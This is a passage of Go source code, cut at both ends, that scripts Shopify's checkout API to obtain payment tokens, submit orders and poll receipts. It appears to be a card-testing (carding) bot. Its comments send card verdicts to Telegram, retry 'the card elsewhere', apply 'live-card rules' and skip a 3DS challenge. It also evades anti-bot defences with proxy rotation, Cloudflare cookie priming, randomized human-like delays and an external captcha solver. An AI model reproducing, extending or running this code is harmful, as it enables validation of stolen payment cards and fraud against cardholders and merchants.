			return opsAbortResult(ctx, gateway, totalPrice, currency)
		}
		shouldFallback := proxyURL != "" && vaultProxyURL != "" // only if the proxy was actually tried
		if shouldFallback {
			log.Printf("[VAULT] all proxy attempts failed (%v) — falling back to DIRECT site=%s", vaultErr, parseHostname(ourl))
			// Direct path keeps its own jar: __cf_bm is bound to the egress IP,
			// so cookies minted through the proxy must not be replayed here.
			directJar := newCookieJar()
			directVaultClient, directErr := newFallbackClient(ua.TLS, directJar, 6)
			if directErr != nil {
				log.Printf("[VAULT] direct client build failed: %v", directErr)
				directVaultClient = nil
			}
			if directVaultClient != nil {
				// Prime CF cookies on the direct path
				primeVaultCF(directVaultClient, "direct")
				// One direct attempt: if the vault is unreachable on both the
				// proxy and the direct route, another retry only eats the
				// deadline. Return a fast proxy/vault error so the caller can
				// retry the card elsewhere.
				oldClient := vaultClient
				vaultClient = directVaultClient
				token, vaultErr = doVault()
				if token != "" {
					log.Printf("[VAULT] direct fallback SUCCESS site=%s", parseHostname(ourl))
				} else if vaultErr != nil {
					log.Printf("[VAULT] direct attempt failed err=%v", vaultErr)
				}
				vaultClient = oldClient
			}
		}
	}

	if token == "" && ctx.Err() != nil {
		return opsAbortResult(ctx, gateway, totalPrice, currency)
	}
	if token == "" {
		errMsg := "Unable to get payment token"
		if vaultErr != nil {
			raw := vaultErr.Error()
			// Classify for Telegram message - short, readable
			switch {
			case strings.Contains(raw, "CF_403"):
				errMsg = "Vault: CF 403 Forbidden (VPS IP blocked)"
			case strings.Contains(raw, "RATE_LIMITED_429"):
				errMsg = "Vault: Rate Limited (429)"
			case strings.Contains(raw, "PROXY_402"):
				errMsg = "Vault: Proxy out of quota (402)"
			case strings.Contains(raw, "TIMEOUT"):
				errMsg = "Vault: Connection Timeout"
			case strings.Contains(raw, "PROXY_CONNECT_FAIL"):
				errMsg = "Vault: Proxy connect failed"
			case strings.Contains(raw, "NO_TOKEN"):
				errMsg = "Vault: No token in response"
			default:
				raw = strings.ReplaceAll(raw, "<", "(")
				raw = strings.ReplaceAll(raw, ">", ")")
				errMsg = "Vault: " + raw
			}
		}
		log.Printf("[VAULT] *** FINAL FAIL *** site=%s proxy=%q err=%v → msg=%q",
			parseHostname(ourl), proxyMasked, vaultErr, errMsg)
		return CheckResult{Success: false, Response: errMsg, Gateway: gateway, Price: totalPrice, Currency: currency}
	}
	log.Printf("[VAULT] *** SUCCESS *** site=%s proxy=%q token_prefix=%s", parseHostname(ourl), proxyMasked, token[:min(len(token), 12)])

	var submitDelivery interface{}
	if !requiresShipping {
		submitDelivery = map[string]interface{}{
			"deliveryLines": []interface{}{map[string]interface{}{
				"selectedDeliveryStrategy": map[string]interface{}{
					"deliveryStrategyMatchingConditions": map[string]interface{}{
						"estimatedTimeInTransit": map[string]interface{}{"any": true},
						"shipments":              map[string]interface{}{"any": true},
					},
					"options": map[string]interface{}{},
				},
				"targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}},
				"deliveryMethodTypes":    []string{"NONE"},
				"expectedTotalPrice":     map[string]interface{}{"any": true},
				"destinationChanged":     true,
			}},
			"noDeliveryRequired":            []interface{}{},
			"useProgressiveRates":           false,
			"prefetchShippingRatesStrategy": nil,
			"supportsSplitShipping":         true,
		}
	} else {
		submitDelivery = map[string]interface{}{
			"deliveryLines": []interface{}{map[string]interface{}{
				"destination": map[string]interface{}{
					"streetAddress": map[string]interface{}{
						"address1": addr.Address1, "address2": "", "city": addr.City,
						"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
						"firstName": firstName, "lastName": lastName,
						"zoneCode": addr.ZoneCode, "phone": addr.Phone,
					},
				},
				"selectedDeliveryStrategy": map[string]interface{}{
					"deliveryStrategyByHandle": map[string]interface{}{
						"handle":             deliveryStrategy,
						"customDeliveryRate": false,
					},
					"options": map[string]interface{}{"phone": addr.Phone},
				},
				"targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}},
				"deliveryMethodTypes":    []string{"SHIPPING"},
				"expectedTotalPrice":     map[string]interface{}{"value": map[string]interface{}{"amount": shippingAmount, "currencyCode": currency}},
				"destinationChanged":     false,
			}},
			"noDeliveryRequired":            []interface{}{},
			"useProgressiveRates":           true,
			"prefetchShippingRatesStrategy": nil,
			"supportsSplitShipping":         true,
		}
	}

	submitVars := map[string]interface{}{
		"input": map[string]interface{}{
			"sessionInput":         map[string]interface{}{"sessionToken": sst},
			"queueToken":           queueToken,
			"discounts":            map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
			"delivery":             submitDelivery,
			"deliveryExpectations": map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
			"merchandise":          map[string]interface{}{"merchandiseLines": merchandiseLines},
			"payment": map[string]interface{}{
				"totalAmount": map[string]interface{}{"any": true},
				"paymentLines": []interface{}{map[string]interface{}{
					"paymentMethod": map[string]interface{}{
						"directPaymentMethod": map[string]interface{}{
							"paymentMethodIdentifier": paymentIdentifier,
							"sessionId":               token,
							"billingAddress": map[string]interface{}{
								"streetAddress": map[string]interface{}{
									"address1": addr.Address1, "address2": "", "city": addr.City,
									"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
									"firstName": firstName, "lastName": lastName,
									"zoneCode": addr.ZoneCode, "phone": addr.Phone,
								},
							},
							"cardSource": nil,
						},
					},
					"amount": map[string]interface{}{"any": true},
					"dueAt":  nil,
				}},
				"billingAddress": map[string]interface{}{
					"streetAddress": map[string]interface{}{
						"address1": addr.Address1, "address2": "", "city": addr.City,
						"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
						"firstName": firstName, "lastName": lastName,
						"zoneCode": addr.ZoneCode, "phone": addr.Phone,
					},
				},
			},
			"buyerIdentity": map[string]interface{}{
				"customer": map[string]interface{}{"presentmentCurrency": currency, "countryCode": addr.CountryCode},
				"email":    email, "emailChanged": false,
				"phoneCountryCode":  addr.CountryCode,
				"marketingConsent":  []interface{}{map[string]interface{}{"email": map[string]interface{}{"value": email}}},
				"shopPayOptInPhone": map[string]interface{}{"number": addr.Phone, "countryCode": addr.CountryCode},
				"rememberMe":        false,
			},
			"taxes":                 negotiationTaxesTerm(taxAmount, currency, taxesIncluded),
			"tip":                   map[string]interface{}{"tipLines": []interface{}{}},
			"note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
			"localizationExtension": map[string]interface{}{"fields": []interface{}{}},
			"nonNegotiableTerms":    nil,
			"optionalDuties":        map[string]interface{}{"buyerRefusesDuties": false},
			"scriptFingerprint": map[string]interface{}{
				"signature": nil, "signatureUuid": nil,
				"lineItemScriptChanges": []interface{}{}, "paymentScriptChanges": []interface{}{},
				"shippingScriptChanges": []interface{}{},
			},
			"cartMetafields": []interface{}{},
		},
		"attemptToken": genAttemptToken(checkoutToken),
		"metafields":   []interface{}{},
		"analytics":    map[string]interface{}{"requestUrl": checkoutFinalURL},
	}

	// Forward checkpointData if Shopify returned it in the proposal
	// api.py line 1287: if checkpoint_data: submit_variables['input']['checkpointData'] = checkpoint_data
	if checkpointData != "" {
		if inp, ok := submitVars["input"].(map[string]interface{}); ok {
			inp["checkpointData"] = checkpointData
		}
	}

	// Optional external solver: only attaches a CaptchaInput when a hook is
	// configured and returned a token (default: no hook, payload unchanged).
	if cv := challengeCaptchaInput(ctx, checkoutFinalURL); cv != nil {
		if inp, ok := submitVars["input"].(map[string]interface{}); ok {
			inp["captcha"] = cv
		}
	}

	// - Submit stage: bounded retry loop -
	// Python reference (shp.py 5930-6364): at most 3 attempts, every one
	// carrying a FRESH attempt token. Shopify invalidates the
	// (checkoutToken, attemptToken) pair once a submit times out, so
	// replaying the exact same payload turns the retry into a fake decline.
	submitMaxAttempts := 3

	// freshSubmitVars copies the submit variables and stamps a fresh
	// attempt token onto the copy - every submit attempt needs its own.
	freshSubmitVars := func() map[string]interface{} {
		cp := deepCopyMap(submitVars)
		if cp == nil {
			cp = map[string]interface{}{}
		}
		cp["attemptToken"] = genAttemptToken(checkoutToken)
		return cp
	}

	// refreshSubmitAmounts re-reads the seller's amounts (tax, the
	// tax-inclusive flag, the checkout total) from a response and pushes
	// them into the submit variables.
	// Python reference: _accum_best (shp.py 5300-5335).
	refreshSubmitAmounts := func(body string) {
		if ti, ok := geoExSellerTaxesIncluded(body); ok {
			taxesIncluded = ti
		}
		if tx := submitSellerTaxAmount(body); tx != "" {
			taxAmount = tx
		}
		if tot := submitSellerTotal(body); tot != "" {
			totalPrice = tot
		}
		if inp, ok := submitVars["input"].(map[string]interface{}); ok {
			if taxes, ok := inp["taxes"].(map[string]interface{}); ok {
				negotiationSetTaxes(taxes, taxAmount, currency, taxesIncluded)
			}
		}
	}

	// reproposeDelivery re-runs the delivery proposal so the delivery
	// state (handle, queue token, session token) is fresh again, and pushes
	// the fresh values into the submit variables.
	// Python reference: shp.py 6149-6238 (PAYMENTS_TERMS_CHANGED /
	// DELIVERY_STRATEGY_CONDITIONS_NOT_SATISFIED).
	reproposeDelivery := func() {
		rpVars := deepCopyMap(proposalVars)
		if rpVars == nil {
			return
		}
		rpVars["queueToken"] = queueToken
		if requiresShipping {
			if dl, ok := rpVars["delivery"].(map[string]interface{}); ok {
				if dlLines, ok := dl["deliveryLines"].([]interface{}); ok && len(dlLines) > 0 {
					if dlLine, ok := dlLines[0].(map[string]interface{}); ok {
						dlLine["selectedDeliveryStrategy"] = map[string]interface{}{
							"deliveryStrategyByHandle": map[string]interface{}{
								"handle":             deliveryStrategy,
								"customDeliveryRate": false,
							},
							"options": map[string]interface{}{},
						}
						dlLine["targetMerchandiseLines"] = map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}}
						dlLine["expectedTotalPrice"] = map[string]interface{}{"value": map[string]interface{}{"amount": shippingAmount, "currencyCode": currency}}
						dlLine["destinationChanged"] = false
					}
				}
			}
		}
		if taxes, ok := rpVars["taxes"].(map[string]interface{}); ok {
			negotiationSetTaxes(taxes, taxAmount, currency, taxesIncluded)
		}
		rpBody := map[string]interface{}{
			"query":         queryProposalDelivery,
			"variables":     rpVars,
			"operationName": "Proposal",
		}
		_, rpText, _ := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, rpBody)
		// A spent budget is caught by the submit loop's own ctx check right
		// after this helper returns.
		if rpText == "" {
			return
		}
		var rpJ map[string]interface{}
		if json.Unmarshal([]byte(rpText), &rpJ) != nil {
			return
		}
		if r := navMap(rpJ, "data", "session", "negotiate", "result"); r != nil {
			if newQT := fmt.Sprintf("%v", r["queueToken"]); newQT != "" && newQT != "<nil>" {
				queueToken = newQT
				proposalVars["queueToken"] = newQT
			}
			if sp := navMap(r, "sellerProposal"); sp != nil {
				if tfv := fmt.Sprintf("%v", sp["transformerFingerprintV2"]); tfv != "" && tfv != "<nil>" {
					proposalVars["transformerFingerprintV2"] = tfv
				}
			}
		}
		if newSST := extractBetween(rpText, `"sessionToken":"`, `"`); newSST != "" {
			sst = newSST
			gqlHeaders["x-checkout-one-session-token"] = sst
		}
		// Fresh delivery handle.
		if newHandle := submitDeliveryHandle(rpText); newHandle != "" {
			deliveryStrategy = newHandle
			if inp, ok := submitVars["input"].(map[string]interface{}); ok {
				if del, ok := inp["delivery"].(map[string]interface{}); ok {
					if dlLines, ok := del["deliveryLines"].([]interface{}); ok && len(dlLines) > 0 {
						if dlLine, ok := dlLines[0].(map[string]interface{}); ok {
							dlLine["selectedDeliveryStrategy"] = map[string]interface{}{
								"deliveryStrategyByHandle": map[string]interface{}{
									"handle":             newHandle,
									"customDeliveryRate": false,
								},
								"options": map[string]interface{}{"phone": addr.Phone},
							}
						}
					}
				}
			}
		}
		// Fresh payment method identifier.
		if pmi := submitSellerPaymentIdentifier(rpText); pmi != "" {
			if inp, ok := submitVars["input"].(map[string]interface{}); ok {
				if pay, ok := inp["payment"].(map[string]interface{}); ok {
					if pls, ok := pay["paymentLines"].([]interface{}); ok && len(pls) > 0 {
						if pl, ok := pls[0].(map[string]interface{}); ok {
							if pm, ok := pl["paymentMethod"].(map[string]interface{}); ok {
								if dpm, ok := pm["directPaymentMethod"].(map[string]interface{}); ok {
									dpm["paymentMethodIdentifier"] = pmi
								}
							}
						}
					}
				}
			}
		}
		if inp, ok := submitVars["input"].(map[string]interface{}); ok {
			inp["queueToken"] = queueToken
			inp["sessionInput"] = map[string]interface{}{"sessionToken": sst}
		}
		refreshSubmitAmounts(rpText)
	}

	var submitText string
	var submitResult map[string]interface{}
	typeName := ""

	// Human gap: time to review the order before clicking "Pay now".
	opsSleepCtx(ctx, time.Duration(150+rand.Intn(250))*time.Millisecond)

submitLoop:
	for attempt := 0; attempt < submitMaxAttempts; attempt++ {
		// No new submit attempt on a spent budget.
		if ctx.Err() != nil {
			return opsAbortResult(ctx, gateway, totalPrice, currency)
		}
		submitVars["attemptToken"] = genAttemptToken(checkoutToken)
		submitBody := map[string]interface{}{
			"query":         mutationSubmit,
			"variables":     submitVars,
			"operationName": "SubmitForCompletion",
		}

		_, submitText, err = doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, submitBody)
		trace.set("submit", submitText)
		if err != nil {
			if ctx.Err() != nil {
				return opsAbortResult(ctx, gateway, totalPrice, currency)
			}
			// Transport timeout (Python _s10_submit, shp.py 4433-4471):
			// swap the attempt token and retry - never a card decision.
			if isTimeoutErr(err) && attempt < submitMaxAttempts-1 {
				continue
			}
			return CheckResult{Success: false, Response: "Submit error: " + err.Error(), Gateway: gateway, Price: totalPrice, Currency: currency}
		}

		if isCaptchaRequired(submitText) {
			// A captcha is an anti-bot block, not a card verdict.
			return botBlockResult("", gateway, totalPrice, currency)
		}

		var submitResp map[string]interface{}
		if json.Unmarshal([]byte(submitText), &submitResp) != nil {
			return CheckResult{Success: false, Response: extractCleanResponse(submitText), Gateway: gateway, Price: totalPrice, Currency: currency}
		}

		submitResult = navMap(submitResp, "data", "submitForCompletion")
		if submitResult == nil {
			return CheckResult{Success: false, Response: extractCleanResponse(submitText), Gateway: gateway, Price: totalPrice, Currency: currency}
		}

		typeName = fmt.Sprintf("%v", submitResult["__typename"])

		// CheckpointDenied - bot detection at submit time
		// (Python shp.py 5968-5978): a definitive block, no retry. The
		// checkpoint marker is the evidence; the display must not read as a
		// card decline.
		if typeName == "CheckpointDenied" {
			return CheckResult{Success: false, Response: "CHECKPOINT_REQUIRED", Code: "CHECKPOINT_REQUIRED", Gateway: gateway, Price: totalPrice, Currency: currency}
		}

		// Top-level GraphQL errors (Python shp.py 6370-6376): the code
		// is surfaced. A body that already carries a receipt is left
		// alone - a partial resolver error must never swallow a
		// finished order.
		if topCode := apiCheckTopLevelErrors(submitText); topCode != "" {
			if !submitBodyHasReceipt(submitResult, submitText) {
				return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(topCode)), Code: rawCodeValue(topCode), Gateway: gateway, Price: totalPrice, Currency: currency}
			}
		}

		// Throttled / TooManyRequests: not a card verdict. A bare throttle is
		// retried after the seller's poll hint with a fresh attempt token; a
		// throttle that still carries a receipt already accepted the payment,
		// so it goes to the receipt handling after the loop instead of
		// burning the remaining attempts and reporting a bare error.
		if typeName == "Throttled" || typeName == "TooManyRequests" {
			if !submitBodyHasReceipt(submitResult, submitText) {
				if attempt < submitMaxAttempts-1 {
					if !opsSleepCtx(ctx, submitThrottleDelay(submitResult)) {
						return opsAbortResult(ctx, gateway, totalPrice, currency)
					}
					continue
				}
				break submitLoop
			}
		}

		if typeName != "SubmitRejected" {
			break submitLoop
		}

		// SubmitRejected: per-error recovery, Python parity
		// (shp.py 5980-6258).
		submitErrs := collectSubmitErrors(submitText)
		action, rawCode := classifySubmitErrors(submitErrs)
		if action == submitRecoverFail && rawCode != "" && isCodeBotDetect(rawCode) {
			// Anti-bot codes never leak and are never a decline: they are
			// reported as a block.
			return botBlockResult(rawCode, gateway, totalPrice, currency)
		}
		if action == submitRecoverNone || action == submitRecoverFail || attempt >= submitMaxAttempts-1 {
			// Nothing to repair, or no attempts left: the existing
			// SubmitRejected handler below decides the outcome.
			break submitLoop
		}

		switch action {
		case submitRecoverRetryToken:
			// Rate limited, or a seller computation that had not
			// finished yet: wait and resubmit with a fresh token.
			if submitHasPendingTerms(submitErrs) {
				if !opsSleepCtx(ctx, submitPendingPollDelay(submitText)) {
					return opsAbortResult(ctx, gateway, totalPrice, currency)
				}
				refreshSubmitAmounts(submitText)
			} else {
				if !opsSleepCtx(ctx, submitRetryDelay) {
					return opsAbortResult(ctx, gateway, totalPrice, currency)
				}
			}
			continue
		case submitRecoverRefreshFlex:
			// The seller's payment-terms template changed: echo its
			// current id back (Python shp.py 6039-6055).
			if id := submitPaymentFlexID(submitText); id != "" {
				if inp, ok := submitVars["input"].(map[string]interface{}); ok {
					if pay, ok := inp["payment"].(map[string]interface{}); ok {
						pay["paymentFlexibilityPaymentTermsTemplate"] = map[string]interface{}{"id": id}
					}
				}
			}
			continue
		case submitRecoverRefreshPMI:
			// The payment method identifier went stale: refresh it
			// from the seller proposal (Python shp.py 6057-6081).
			if id := submitSellerPaymentIdentifier(submitText); id != "" {
				if inp, ok := submitVars["input"].(map[string]interface{}); ok {
					if pay, ok := inp["payment"].(map[string]interface{}); ok {
						if pls, ok := pay["paymentLines"].([]interface{}); ok && len(pls) > 0 {
							if pl, ok := pls[0].(map[string]interface{}); ok {
								if pm, ok := pl["paymentMethod"].(map[string]interface{}); ok {
									if dpm, ok := pm["directPaymentMethod"].(map[string]interface{}); ok {
										dpm["paymentMethodIdentifier"] = id
									}
								}
							}
						}
					}
				}
			}
			continue
		case submitRecoverRefreshFinger:
			// The transformer fingerprint is only revealed by the
			// seller at submit time (Python shp.py 6083-6113).
			if fp := submitTransformerFingerprint(submitText); fp != "" {
				if inp, ok := submitVars["input"].(map[string]interface{}); ok {
					inp["transformerFingerprintV2"] = fp
				}
			}
			continue
		case submitRecoverRefreshTaxes:
			// The seller's tax-inclusive status differs from the one
			// the checkout HTML showed (Python shp.py 6115-6147).
			refreshSubmitAmounts(submitText)
			continue
		case submitRecoverRepropose:
			// The delivery strategy went stale between the proposal
			// and the submit (Python shp.py 6149-6238).
			reproposeDelivery()
			continue
		}
		break submitLoop
	}

	// submitReceiptVerdict turns a submit body that carries a receipt into a
	// verdict: a processed receipt is the order, any other receipt is polled.
	// Shared by the submit success shapes and by a Throttled / TooManyRequests
	// answer that still carries a receipt (the payment was accepted before the
	// throttle). The bool reports whether the body carried a receipt at all.
	submitReceiptVerdict := func(result map[string]interface{}, body string) (CheckResult, bool) {
		receiptRaw := navMap(result, "receipt")
		if len(receiptRaw) == 0 {
			return CheckResult{}, false
		}
		if fmt.Sprintf("%v", receiptRaw["__typename"]) == "ProcessedReceipt" {
			if po := navMap(receiptRaw, "purchaseOrder"); po != nil {
				if tp := navMap(po, "totalAmountToPay"); tp != nil {
					if a := fmt.Sprintf("%v", tp["amount"]); a != "" && a != "<nil>" {
						totalPrice = a
					}
					if c := fmt.Sprintf("%v", tp["currencyCode"]); c != "" && c != "<nil>" {
						currency = c
					}
				}
			}
			return CheckResult{Success: true, Response: "ORDER_PLACED", Gateway: gateway, Price: totalPrice, Currency: currency}, true
		}

		// Need to poll - get receipt ID
		receiptID := fmt.Sprintf("%v", receiptRaw["id"])
		if receiptID == "" || receiptID == "<nil>" {
			// The submit body may carry the id under another shape.
			receiptID = pollReceiptID(body)
		}
		if receiptID == "" {
			return CheckResult{Success: false, Response: "No receipt ID", Gateway: gateway, Price: totalPrice, Currency: currency}, true
		}

		// Poll for the receipt verdict (Python parity: up to 8 polls, a
		// 60s wall-clock guard, transport errors are never a card
		// verdict, and the 3DS offsite challenge is bypassed once).
		return pollReceiptStage(ctx, client, gqlURL, gqlHeaders, receiptID, sst, gateway, totalPrice, currency, trace), true
	}

	switch typeName {
	case "SubmitSuccess", "SubmitAlreadyAccepted", "SubmittedForCompletion", "SubmitSuccessWithReceipt":
		// Mirror Python exactly:
		// 1. ProcessedReceipt -> ORDER_PLACED immediately
		// 2. ProcessingReceipt/WaitingReceipt -> poll loop
		// 3. No receipt or no ID -> no verdict
		// 4. FailedReceipt -> pollFailedVerdict (bank answer / live-card rules)
		if res, ok := submitReceiptVerdict(submitResult, submitText); ok {
			return res
		}
		// Python: "if not receipt: return False, 'No receipt in submit response'"
		return CheckResult{Success: false, Response: "SubmitSuccess but no receipt", Gateway: gateway, Price: totalPrice, Currency: currency}

	case "SubmitFailed":
		reason := fmt.Sprintf("%v", submitResult["reason"])
		reasonLower := strings.ToLower(reason)
		// Python: if reason contains delivery-changed language, do one re-submit attempt
		sfDeliveryChanged := strings.Contains(reasonLower, "delivery details may have changed") ||
			strings.Contains(reasonLower, "delivery has changed") ||
			strings.Contains(reasonLower, "delivery_delivery_line_detail") ||
			strings.Contains(reasonLower, "delivery line")
		if sfDeliveryChanged && !deliveryRetried {
			deliveryRetried = true
			sfCopy := freshSubmitVars()
			sfData := map[string]interface{}{"query": mutationSubmit, "variables": sfCopy, "operationName": "SubmitForCompletion"}
			_, sfTxt, _ := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, sfData)
			if ctx.Err() != nil {
				return opsAbortResult(ctx, gateway, totalPrice, currency)
			}
			if sfTxt != "" {
				var sfJ map[string]interface{}
				if json.Unmarshal([]byte(sfTxt), &sfJ) == nil {
					if sfR := navMap(sfJ, "data", "submitForCompletion"); sfR != nil {
						sfT := fmt.Sprintf("%v", sfR["__typename"])
						if sfT == "SubmitSuccess" || sfT == "SubmitAlreadyAccepted" || sfT == "SubmittedForCompletion" || sfT == "SubmitSuccessWithReceipt" {
							return evalRetrySubmit(ctx, sfR, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency, trace)
						}
					}
				}
			}
		}
		return CheckResult{Success: false, Response: extractCleanResponse(reason), Code: codeFromMessage(reason), Gateway: gateway, Price: totalPrice, Currency: currency}

	case "SubmitRejected":
		errs := navSlice(submitResult, "errors")
		firstCode := ""
		firstMsg := ""
		for _, e := range errs {
			em, ok := e.(map[string]interface{})
			if !ok {
				continue
			}
			code := fmt.Sprintf("%v", em["code"])
			locMsg := fmt.Sprintf("%v", em["localizedMessage"])
			nonLocMsg := fmt.Sprintf("%v", em["nonLocalizedMessage"])
			if code == "<nil>" {
				code = ""
			}
			combinedLower := strings.ToLower(locMsg + " " + nonLocMsg + " " + code)

			// - Retry 1: delivery line changed -
			isDeliveryChanged := strings.Contains(code, "DELIVERY_DELIVERY_LINE_DETAIL") ||
				strings.Contains(code, "DELIVERY_LINE_DETAIL") ||
				strings.Contains(combinedLower, "delivery details may have changed") ||
				strings.Contains(combinedLower, "verify your shipping") ||
				strings.Contains(combinedLower, "shipping method")

			if isDeliveryChanged {
				// Digital: re-propose with NONE strategy, get fresh queueToken, re-submit
				if !requiresShipping {
					dBody := map[string]interface{}{
						"query": queryProposalShipping,
						"variables": map[string]interface{}{
							"sessionInput": map[string]interface{}{"sessionToken": sst},
							"queueToken":   queueToken,
							"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
							"delivery": map[string]interface{}{
								"deliveryLines": []interface{}{map[string]interface{}{
									"selectedDeliveryStrategy": map[string]interface{}{
										"deliveryStrategyMatchingConditions": map[string]interface{}{
											"estimatedTimeInTransit": map[string]interface{}{"any": true},
											"shipments":              map[string]interface{}{"any": true},
										},
										"options": map[string]interface{}{},
									},
									"targetMerchandiseLines": map[string]interface{}{"any": true},
									"deliveryMethodTypes":    []string{"NONE"},
									"expectedTotalPrice":     map[string]interface{}{"any": true},
									"destinationChanged":     true,
								}},
								"noDeliveryRequired":            []interface{}{},
								"useProgressiveRates":           false,
								"prefetchShippingRatesStrategy": nil,
								"supportsSplitShipping":         true,
							},
							"deliveryExpectations":  map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
							"merchandise":           map[string]interface{}{"merchandiseLines": merchandiseLines},
							"payment":               map[string]interface{}{"totalAmount": map[string]interface{}{"any": true}, "paymentLines": []interface{}{}, "billingAddress": map[string]interface{}{"streetAddress": map[string]interface{}{"address1": "", "city": "", "countryCode": addr.CountryCode, "lastName": "", "zoneCode": addr.ZoneCode, "phone": ""}}},
							"buyerIdentity":         proposalVars["buyerIdentity"],
							"tip":                   map[string]interface{}{"tipLines": []interface{}{}},
							"taxes":                 proposalVars["taxes"],
							"note":                  map[string]interface{}{"message": nil, "customAttributes": []interface{}{}},
							"localizationExtension": map[string]interface{}{"fields": []interface{}{}},
							"nonNegotiableTerms":    nil,
							"scriptFingerprint":     proposalVars["scriptFingerprint"],
							"optionalDuties":        map[string]interface{}{"buyerRefusesDuties": false},
						},
						"operationName": "Proposal",
					}
					_, dTxt, _ := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "Proposal"}, gqlHeaders, dBody)
					if ctx.Err() != nil {
						return opsAbortResult(ctx, gateway, totalPrice, currency)
					}
					newQT := queueToken
					if dj := func() map[string]interface{} {
						var m map[string]interface{}
						json.Unmarshal([]byte(dTxt), &m)
						return m
					}(); dj != nil {
						if r := navMap(dj, "data", "session", "negotiate", "result"); r != nil {
							if qt := fmt.Sprintf("%v", r["queueToken"]); qt != "" && qt != "<nil>" {
								newQT = qt
							}
						}
					}
					// Re-submit with fresh queueToken + any-delivery
					dsv := freshSubmitVars()
					if inp, ok := dsv["input"].(map[string]interface{}); ok {
						inp["queueToken"] = newQT
						inp["delivery"] = map[string]interface{}{
							"deliveryLines": []interface{}{map[string]interface{}{
								"selectedDeliveryStrategy": map[string]interface{}{
									"deliveryStrategyMatchingConditions": map[string]interface{}{
										"estimatedTimeInTransit": map[string]interface{}{"any": true},
										"shipments":              map[string]interface{}{"any": true},
									},
									"options": map[string]interface{}{},
								},
								"targetMerchandiseLines": map[string]interface{}{"lines": []interface{}{map[string]interface{}{"stableId": stableID}}},
								"deliveryMethodTypes":    []string{"NONE"},
								"expectedTotalPrice":     map[string]interface{}{"any": true},
								"destinationChanged":     true,
							}},
							"noDeliveryRequired":            []interface{}{},
							"useProgressiveRates":           false,
							"prefetchShippingRatesStrategy": nil,
							"supportsSplitShipping":         true,
						}
					}
					dsd := map[string]interface{}{"query": mutationSubmit, "variables": dsv, "operationName": "SubmitForCompletion"}
					_, dst, _ := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "SubmitForCompletion"}, gqlHeaders, dsd)
					if dst != "" {
						var dj2 map[string]interface{}
						if json.Unmarshal([]byte(dst), &dj2) == nil {
							if sr := navMap(dj2, "data", "submitForCompletion"); sr != nil {
								t2 := fmt.Sprintf("%v", sr["__typename"])
								if t2 == "SubmitSuccess" || t2 == "SubmitAlreadyAccepted" || t2 == "SubmittedForCompletion" || t2 == "SubmitSuccessWithReceipt" {
									return evalRetrySubmit(ctx, sr, client, gqlURL, gqlHeaders, sst, gateway, totalPrice, currency, trace)
								} else if t2 == "SubmitFailed" {
									return CheckResult{Success: false, Response: extractCleanResponse(fmt.Sprintf("%v", sr["reason"])), Code: codeFromMessage(fmt.Sprintf("%v", sr["reason"])), Gateway: gateway, Price: totalPrice, Currency: currency}
								} else if t2 == "SubmitRejected" {
									errs2 := navSlice(sr, "errors")
									if len(errs2) > 0 {
										if em2, ok := errs2[0].(map[string]interface{}); ok {
											c2 := fmt.Sprintf("%v", em2["code"])
											lm2 := fmt.Sprintf("%v", em2["localizedMessage"])
											if c2 != "" && c2 != "<nil>" {
												return CheckResult{Success: false, Response: extractCleanResponse(c2), Code: rawCodeValue(c2), Gateway: gateway, Price: totalPrice, Currency: currency}
											}
											return CheckResult{Success: false, Response: extractCleanResponse(lm2), Gateway: gateway, Price: totalPrice, Currency: currency}
										}
									}
								}
							}
						}
					}
					return CheckResult{Success: false, Response: "DELIVERY_OPTIONS_CHANGED", Gateway: gateway, Price: totalPrice, Currency: currency}
				}

				// Physical: re-propose shipping - get fresh handle - re-propose delivery - re-submit
				fp1Body := map[string]interface{}{
					"query": queryProposalShipping,
					"variables": map[string]interface{}{
						"sessionInput": map[string]interface{}{"sessionToken": sst},
						"queueToken":   queueToken,
						"discounts":    map[string]interface{}{"lines": []interface{}{}, "acceptUnexpectedDiscounts": true},
						"delivery": map[string]interface{}{
							"deliveryLines": []interface{}{map[string]interface{}{
								"destination": map[string]interface{}{
									"partialStreetAddress": map[string]interface{}{
										"address1": addr.Address1, "address2": "", "city": addr.City,
										"countryCode": addr.CountryCode, "postalCode": addr.PostalCode,
										"firstName": firstName, "lastName": lastName,
										"zoneCode": addr.ZoneCode, "phone": addr.Phone,
									},
								},
								"selectedDeliveryStrategy": map[string]interface{}{
									"deliveryStrategyMatchingConditions": map[string]interface{}{
										"estimatedTimeInTransit": map[string]interface{}{"any": true},
										"shipments":              map[string]interface{}{"any": true},
									},
									"options": map[string]interface{}{},
								},
								"targetMerchandiseLines": map[string]interface{}{"any": true},
								"deliveryMethodTypes":    []string{"SHIPPING"},
								"expectedTotalPrice":     map[string]interface{}{"any": true},
								"destinationChanged":     false,
							}},
							"noDeliveryRequired":            []interface{}{},
							"useProgressiveRates":           false,
							"prefetchShippingRatesStrategy": nil,
							"supportsSplitShipping":         true,
						},
						"deliveryExpectations":  map[string]interface{}{"deliveryExpectationLines": []interface{}{}},
						"merchandise":           map[string]interface{}{"merchandiseLines": merchandiseLines},
						"payment":               map[string]interface{}{"totalAmount": map[string]interface{}{"any": true}, "paymentLines": []interface{}{}, "billingAddress": map[string]interface{}{"streetAddress": map[string]interface{}{"address1": "", "city": "", "countryCode": addr.CountryCode, "lastName": "", "zoneCode": addr.ZoneCode, "phone": ""}}},
						"buyerIdentity":         proposalVars["buyerIdentity"],
